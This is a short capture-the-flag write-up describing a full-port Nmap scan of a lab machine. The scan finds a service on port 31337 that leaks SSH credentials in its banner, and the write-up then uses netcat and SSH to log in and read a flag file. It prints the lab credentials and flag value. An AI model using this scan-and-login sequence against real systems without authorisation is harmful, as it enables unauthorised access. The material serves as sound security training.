# Nmap Recon → Credential Leak via Service Banner

A short, focused exercise in using a full-port Nmap scan to find something a
quick top-1000 scan would miss: a non-standard service on a high port that
leaks SSH credentials directly in its connection banner.

## Walkthrough

### 1. Full TCP port scan with service/version detection

```
nmap -sC -sV -p- 10.112.186.99
```

Scanning all 65535 ports (not just the common ones) turns up three open ports:
regular SSH on 22, a second SSH listener on 2222, and something on
**31337** that Nmap can't identify (`Elite?`) despite getting data back from
every probe it sent (`NULL`, `GetRequest`, `SIPOptions`, `GenericLines`,
`HTTPOptions`, and more). Whatever's listening there responds with the exact
same text no matter what's sent to it - and that text is a plaintext
credential pair:

```
In case I forget - user:pass
ubuntu:Dafdas!!/str0ng
```

![Full port scan finds a leaking service on 31337](screenshots/01-nmap-full-port-scan.png)

This is the actual point of the exercise: a default/top-1000 Nmap scan
wouldn't have touched port 31337 at all, so the credentials would never have
surfaced. Scanning the full range is what found it.

### 2. Confirm the leak and log in

```
nc 10.112.186.99 31337
```

Connecting directly with netcat reproduces the same banner on demand - it's
not a fluke of one Nmap probe, the service just prints those credentials to
anyone who connects. Taking them at face value and trying them against the
regular SSH port works immediately:

```
ssh ubuntu@10.112.186.99 -p 22
```

![Netcat confirms the banner, then SSH logs in with the leaked credentials](screenshots/02-netcat-banner-ssh-login.png)

### 3. Grab the flag

Inside the box, `/home/ubuntu` is empty, but a sibling `user` directory one
level up holds the target file:

```
cd ..
ls user/
cat user/flag.txt
```

```
flag{251f309497a18888dde5222761ea88e4}
```

![Flag captured](screenshots/03-flag-captured.png)

## Takeaway

Full-range port scans matter. A top-1000-ports scan is the default for a
reason (speed), but it also means anything hiding above port 1024 - like the
"forgot my own password so I'll just print it to whoever connects" service
here - gets missed entirely. `-p-` costs more time; this box is the reason
that trade-off is worth making at least once per target.
